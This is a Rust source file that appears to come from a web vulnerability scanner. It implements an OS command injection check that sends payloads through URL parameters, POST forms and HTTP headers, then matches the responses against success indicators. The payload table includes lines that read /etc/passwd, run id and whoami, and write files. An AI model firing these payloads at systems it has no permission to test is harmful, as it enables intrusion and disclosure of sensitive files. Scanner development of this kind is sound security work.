use async_trait::async_trait;
use regex::Regex;
use reqwest::Client;

use crate::core::scanner::checks::base::targets::extract_all_params;
use crate::core::scanner::checks::VulnerabilityCheck;
use crate::core::scanner::crawler::ScanTarget;
use crate::core::scanner::findings::{Confidence, Evidence, Finding, Severity, VulnerabilityType};
use crate::shared::error::BurpResult;

pub struct CommandInjectionCheck;

/// Command injection payloads for different operating systems
pub const CMD_INJ_PAYLOADS: &[(&str, &str, bool)] = &[
    // Basic command injection
    ("|", "Pipe", false),
    (";", "Semicolon", false),
    ("&", "Ampersand", false),
    ("&&", "Double Ampersand", false),
    ("||", "Double Pipe", false),
    ("`", "Backtick", false),
    ("$", "Dollar (var expansion)", false),
    ("$(", "Command substitution", false),
    // Unix/Linux specific
    ("| ls", "List directory (Unix)", false),
    ("; ls", "List directory with semicolon (Unix)", false),
    ("| cat /etc/passwd", "Read passwd (Unix)", false),
    (
        "; cat /etc/passwd",
        "Read passwd with semicolon (Unix)",
        false,
    ),
    ("| id", "Show user info (Unix)", false),
    ("; id", "Show user info with semicolon (Unix)", false),
    ("| whoami", "Show current user (Unix)", false),
    ("; whoami", "Show current user with semicolon (Unix)", false),
    ("| uname -a", "System info (Unix)", false),
    ("; uname -a", "System info with semicolon (Unix)", false),
    // Windows specific
    ("| dir", "List directory (Windows)", false),
    ("; dir", "List directory with semicolon (Windows)", false),
    ("| whoami", "Show user (Windows)", false),
    ("; whoami", "Show user with semicolon (Windows)", false),
    ("| systeminfo", "System info (Windows)", false),
    (
        "; systeminfo",
        "System info with semicolon (Windows)",
        false,
    ),
    // Time-based payloads (for blind command injection)
    ("| sleep 5", "Sleep 5 seconds (Unix)", true),
    ("; sleep 5", "Sleep 5 seconds with semicolon (Unix)", true),
    ("| ping -c 5 127.0.0.1", "Ping delay (Unix)", true),
    (
        "; ping -c 5 127.0.0.1",
        "Ping delay with semicolon (Unix)",
        true,
    ),
    ("| timeout 5", "Timeout (Unix)", true),
    ("; timeout 5", "Timeout with semicolon (Unix)", true),
    // Windows time-based
    ("| ping -n 5 127.0.0.1", "Ping delay (Windows)", true),
    (
        "; ping -n 5 127.0.0.1",
        "Ping delay with semicolon (Windows)",
        true,
    ),
    ("| timeout 5", "Timeout (Windows)", true),
    ("; timeout 5", "Timeout with semicolon (Windows)", true),
    // File write attempts
    (
        "| echo 'hacked' > /tmp/test.txt",
        "Write file (Unix)",
        false,
    ),
    (
        "; echo 'hacked' > /tmp/test.txt",
        "Write file with semicolon (Unix)",
        false,
    ),
    (
        "| echo hacked > C:\\Windows\\Temp\\test.txt",
        "Write file (Windows)",
        false,
    ),
    // Command chaining
    (
        "| cat /etc/passwd | head -1",
        "Chained commands (Unix)",
        false,
    ),
    (
        "; cat /etc/passwd | head -1",
        "Chained commands with semicolon (Unix)",
        false,
    ),
    // Encoding bypass attempts
    ("%7C", "URL-encoded pipe", false),
    ("%3B", "URL-encoded semicolon", false),
    ("%26", "URL-encoded ampersand", false),
];

/// Parameters that might be vulnerable to command injection
pub const CMD_INJ_PARAMS: &[&str] = &[
    "cmd",
    "command",
    "exec",
    "execute",
    "run",
    "shell",
    "query",
    "q",
    "search",
    "input",
    "data",
    "file",
    "filename",
    "path",
    "url",
    "domain",
    "host",
    "ip",
    "server",
    "address",
    "dest",
    "destination",
    "target",
    "action",
    "ping",
    "nslookup",
    "dig",
    "traceroute",
];

/// Indicators that command injection was successful
pub const CMD_INJ_SUCCESS_INDICATORS: &[&str] = &[
    "root:x:",
    "daemon:x:",
    "bin/x:",
    "etc/passwd",
    "etc/shadow",
    "etc/group",
    "uid=",
    "gid=",
    "groups=",
    "total ",
    "drwx",
    "-rw-r",
    "command not found",
    "sh: ",
    "bash: ",
    "syntax error",
    "permission denied",
    "access denied",
    "windows",
    "microsoft",
    "volume in drive",
    "directory of ",
    "hacked",
    "test.txt",
];

/// Common shell metacharacters
pub const SHELL_METACHARACTERS: &[char] = &[
    '|', ';', '&', '`', '$', '(', ')', '<', '>', '{', '}', '[', ']', '!', '\\', '\n', '\r',
];

#[async_trait]
impl VulnerabilityCheck for CommandInjectionCheck {
    fn name(&self) -> &str {
        "cmd_inj"
    }

    fn description(&self) -> &str {
        "Detects Command Injection vulnerabilities (OS command injection)"
    }

    fn vulnerability_types(&self) -> Vec<VulnerabilityType> {
        vec![
            VulnerabilityType::SensitiveDataExposure,
            VulnerabilityType::InformationDisclosure,
        ]
    }

    fn needs_params(&self) -> bool {
        true
    }

    async fn check_with_params(
        &self,
        url: &str,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Get baseline response for comparison
        let baseline_body = match client.get(url).send().await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => String::new(),
        };

        // Test each parameter with command injection payloads
        for param in params {
            for (payload, _description, is_time_based) in CMD_INJ_PAYLOADS {
                let test_url = match crate::core::scanner::checks::base::utils::replace_url_param(url, param, payload) {
                    Some(u) => u,
                    None => continue,
                };

                let start = std::time::Instant::now();
                let response = client.get(&test_url).send().await;
                let elapsed = start.elapsed();

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();

                    // Response must differ from baseline
                    if body == baseline_body {
                        continue;
                    }

                    let body_lower = body.to_lowercase();
                    let baseline_lower = baseline_body.to_lowercase();

                    // Check if the response contains indicators of successful command injection
                    // Only flag if the indicator is NEW (not in baseline)
                    let is_injection_successful = CMD_INJ_SUCCESS_INDICATORS
                        .iter()
                        .any(|indicator| {
                            let ind_lower = indicator.to_lowercase();
                            body_lower.contains(&ind_lower) && !baseline_lower.contains(&ind_lower)
                        });

                    // Check if the payload appears in the response (reflection, not in baseline)
                    let is_reflected = body.contains(payload) && !baseline_body.contains(payload);

                    // For time-based payloads, check if the response took significantly longer
                    let is_time_based_success = *is_time_based && elapsed.as_secs() >= 3;

                    if is_injection_successful || is_reflected || is_time_based_success {
                        let mut confidence = Confidence::Tentative;
                        let mut severity = Severity::High;

                        // Increase confidence if we see actual command output
                        if body_lower.contains("root:x:")
                            || body_lower.contains("uid=")
                            || body_lower.contains("total ")
                        {
                            confidence = Confidence::Certain;
                            severity = Severity::Critical;
                        }

                        findings.push(
                            Finding::new(
                                VulnerabilityType::SensitiveDataExposure,
                                severity,
                                confidence,
                                format!("Command Injection vulnerability in parameter '{}'", param),
                                url.to_string(),
                                Evidence {
                                    request: format!("GET {}?{}={}", url, param, payload),
                                    response: "Command injection payload executed or reflected".to_string(),
                                    response_snippet: Some(body.clone()),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(&format!(
                                "The parameter '{}' appears to be vulnerable to command injection. \
                                 The payload '{}' was executed or reflected in the response. \
                                 This allows attackers to execute arbitrary system commands.",
                                param, payload
                            ))
                            .with_remediation(
                                "Never pass user input directly to system commands. \
                                 Use parameterized APIs or libraries instead of shell commands. \
                                 If shell access is necessary, use strict allowlists for permitted characters. \
                                 Validate and sanitize all user input. \
                                 Use the principle of least privilege for command execution.",
                            )
                            .with_cwe("CWE-78")
                            .with_cvss(9.8),
                        );
                        // Only report once per parameter
                        break;
                    }
                }
            }
        }

        // Test for command injection in POST body
        findings.extend(self.check_post_body_injection(url, params, client).await?);

        // Test for command injection via headers
        findings.extend(self.check_header_injection(url, client).await?);

        Ok(findings)
    }

    async fn check_with_target(
        &self,
        target: &ScanTarget,
        params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let params = if params.is_empty() {
            url::Url::parse(&target.url)
                .map(|u| u.query_pairs().map(|(k, _)| k.to_string()).collect())
                .unwrap_or_default()
        } else {
            params.to_vec()
        };
        self.check_with_params(&target.url, &params, client).await
    }

    async fn check(&self, url: &str, client: &Client) -> BurpResult<Vec<Finding>> {
        let params = extract_all_params(url, None);
        self.check_with_params(url, &params, client).await
    }
}

impl CommandInjectionCheck {
    /// Check for command injection in POST body
    async fn check_post_body_injection(
        &self,
        url: &str,
        _params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Get baseline for comparison
        let baseline_body = match client.get(url).send().await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => String::new(),
        };

        // Try to find a form on the page first
        let response = client.get(url).send().await;
        if let Ok(resp) = response {
            let body = resp.text().await.unwrap_or_default();

            // Look for forms that might be vulnerable
            if let Some(form_action) = extract_first_form_action(&body) {
                // Try to submit with command injection payloads
                for (payload, _description, _) in CMD_INJ_PAYLOADS {
                    let form_data = [("test", payload)];
                    let form_action = form_action.clone();

                    let start = std::time::Instant::now();
                    let post_response = client.post(&form_action).form(&form_data).send().await;
                    let _elapsed = start.elapsed();

                    if let Ok(post_resp) = post_response {
                        let post_body = post_resp.text().await.unwrap_or_default();

                        // Skip if same as baseline
                        if post_body == baseline_body {
                            continue;
                        }

                        let post_body_lower = post_body.to_lowercase();
                        let baseline_lower = baseline_body.to_lowercase();

                        let is_injection_successful = CMD_INJ_SUCCESS_INDICATORS
                            .iter()
                            .any(|indicator| {
                                let ind_lower = indicator.to_lowercase();
                                post_body_lower.contains(&ind_lower) && !baseline_lower.contains(&ind_lower)
                            });

                        if is_injection_successful {
                            let form_action_clone = form_action.clone();
                            findings.push(
                                Finding::new(
                                    VulnerabilityType::SensitiveDataExposure,
                                    Severity::Critical,
                                    Confidence::Firm,
                                    format!(
                                        "Command Injection in POST body at {}",
                                        form_action_clone
                                    ),
                                    form_action_clone,
                                    Evidence {
                                        request: format!(
                                            "POST {} with payload: {}",
                                            form_action, payload
                                        ),
                                        response: "Command injection successful in POST body"
                                            .to_string(),
                                        response_snippet: Some(post_body.clone()),
                                        payload: Some(payload.to_string()),
                                        highlighting: None,
                                    },
                                )
                                .with_description(&format!(
                                    "Command injection vulnerability detected in POST body at {}. \
                                     Payload '{}' was executed successfully.",
                                    form_action, payload
                                ))
                                .with_remediation(
                                    "Validate and sanitize all POST body parameters. \
                                     Use parameterized APIs instead of shell commands. \
                                     Implement input validation with strict allowlists.",
                                )
                                .with_cwe("CWE-78")
                                .with_cvss(9.8),
                            );
                            break;
                        }
                    }
                }
            }
        }

        Ok(findings)
    }

    /// Check for command injection via headers
    async fn check_header_injection(&self, url: &str, client: &Client) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();

        // Get baseline for comparison
        let baseline_body = match client.get(url).send().await {
            Ok(r) => r.text().await.unwrap_or_default(),
            Err(_) => String::new(),
        };

        let headers_to_test = &[
            "User-Agent",
            "Referer",
            "X-Forwarded-For",
            "X-Forwarded-Host",
            "Host",
            "Origin",
            "Cookie",
        ];

        for header_name in headers_to_test {
            for (payload, _, _) in CMD_INJ_PAYLOADS {
                let mut headers = reqwest::header::HeaderMap::new();
                headers.insert(
                    reqwest::header::HeaderName::from_bytes(header_name.as_bytes()).unwrap(),
                    reqwest::header::HeaderValue::from_str(payload).unwrap(),
                );

                let response = client.get(url).headers(headers).send().await;

                if let Ok(resp) = response {
                    let body = resp.text().await.unwrap_or_default();

                    // Skip if same as baseline
                    if body == baseline_body {
                        continue;
                    }

                    let body_lower = body.to_lowercase();
                    let baseline_lower = baseline_body.to_lowercase();

                    let is_injection_successful = CMD_INJ_SUCCESS_INDICATORS
                        .iter()
                        .any(|indicator| {
                            let ind_lower = indicator.to_lowercase();
                            body_lower.contains(&ind_lower) && !baseline_lower.contains(&ind_lower)
                        });

                    if is_injection_successful {
                        findings.push(
                            Finding::new(
                                VulnerabilityType::SensitiveDataExposure,
                                Severity::Critical,
                                Confidence::Firm,
                                format!("Command Injection via header '{}'", header_name),
                                url.to_string(),
                                Evidence {
                                    request: format!(
                                        "GET {} with header {}: {}",
                                        url, header_name, payload
                                    ),
                                    response: "Command injection successful via header".to_string(),
                                    response_snippet: Some(body.clone()),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(&format!(
                                "Command injection vulnerability detected via header '{}'. \
                                 The payload '{}' was executed successfully.",
                                header_name, payload
                            ))
                            .with_remediation(
                                "Never use HTTP headers directly in system commands. \
                                 Validate and sanitize all header values. \
                                 Use allowlists for permitted header values.",
                            )
                            .with_cwe("CWE-78")
                            .with_cvss(9.8),
                        );
                        break;
                    }
                }
            }
        }

        Ok(findings)
    }
}

/// Extract the action URL from the first form in HTML
fn extract_first_form_action(html: &str) -> Option<String> {
    let form_regex = Regex::new(r#"(?i)<form\s+[^>]*action\s*=\s*["']([^"']*)["']"#).unwrap();
    form_regex
        .captures(html)
        .and_then(|cap| cap.get(1))
        .map(|m| m.as_str().to_string())
}

/// Check if a string contains shell metacharacters
pub fn contains_shell_metacharacters(input: &str) -> bool {
    SHELL_METACHARACTERS.iter().any(|c| input.contains(*c))
}

/// Check if a string might be vulnerable to command injection
pub fn is_potentially_vulnerable_to_cmd_inj(input: &str) -> bool {
    input.contains('|')
        || input.contains(';')
        || input.contains('&')
        || input.contains('$')
        || input.contains('`')
        || input.contains('>')
        || input.contains('<')
        || input.contains("\\(")
        || input.contains("${")
}

/// Generate safe payloads for testing (won't execute harmful commands)
pub fn generate_safe_test_payloads() -> Vec<String> {
    vec![
        "| echo test".to_string(),
        "; echo test".to_string(),
        "& echo test".to_string(),
        "`echo test`".to_string(),
        "$(echo test)".to_string(),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn cmd_inj_check_name_and_description() {
        let check = CommandInjectionCheck;
        assert_eq!(check.name(), "cmd_inj");
        assert!(!check.description().is_empty());
    }

    #[test]
    fn cmd_inj_check_vulnerability_types() {
        let check = CommandInjectionCheck;
        let types = check.vulnerability_types();
        assert_eq!(types.len(), 2);
        assert!(types.contains(&VulnerabilityType::SensitiveDataExposure));
        assert!(types.contains(&VulnerabilityType::InformationDisclosure));
    }

    #[test]
    fn cmd_inj_check_needs_params() {
        let check = CommandInjectionCheck;
        assert!(check.needs_params());
    }

    #[test]
    fn contains_shell_metacharacters_true() {
        assert!(contains_shell_metacharacters("test | ls"));
        assert!(contains_shell_metacharacters("test; ls"));
        assert!(contains_shell_metacharacters("test & ls"));
        assert!(contains_shell_metacharacters("test `ls`"));
        assert!(contains_shell_metacharacters("test $(ls)"));
        assert!(contains_shell_metacharacters("test > file"));
    }

    #[test]
    fn contains_shell_metacharacters_false() {
        assert!(!contains_shell_metacharacters("test"));
        assert!(!contains_shell_metacharacters("hello world"));
    }

    #[test]
    fn is_potentially_vulnerable_true() {
        assert!(is_potentially_vulnerable_to_cmd_inj("test | ls"));
        assert!(is_potentially_vulnerable_to_cmd_inj("test; ls"));
        assert!(is_potentially_vulnerable_to_cmd_inj("test && ls"));
    }

    #[test]
    fn is_potentially_vulnerable_false() {
        assert!(!is_potentially_vulnerable_to_cmd_inj("test"));
    }

    #[test]
    fn extract_first_form_action_basic() {
        let html = r#"<form action="/submit" method="post"></form>"#;
        assert_eq!(extract_first_form_action(html), Some("/submit".to_string()));
    }

    #[test]
    fn extract_first_form_action_no_form() {
        let html = r#"<div>No form here</div>"#;
        assert_eq!(extract_first_form_action(html), None);
    }

    #[test]
    fn generate_safe_test_payloads_not_empty() {
        let payloads = generate_safe_test_payloads();
        assert!(!payloads.is_empty());
        assert!(payloads.len() >= 5);
    }

    #[test]
    fn cmd_inj_params_include_common_names() {
        assert!(CMD_INJ_PARAMS.contains(&"cmd"));
        assert!(CMD_INJ_PARAMS.contains(&"command"));
        assert!(CMD_INJ_PARAMS.contains(&"exec"));
        assert!(CMD_INJ_PARAMS.contains(&"query"));
    }

    #[test]
    fn cmd_inj_success_indicators_include_common_output() {
        assert!(CMD_INJ_SUCCESS_INDICATORS.contains(&"root:x:"));
        assert!(CMD_INJ_SUCCESS_INDICATORS.contains(&"uid="));
        assert!(CMD_INJ_SUCCESS_INDICATORS.contains(&"total "));
    }
}
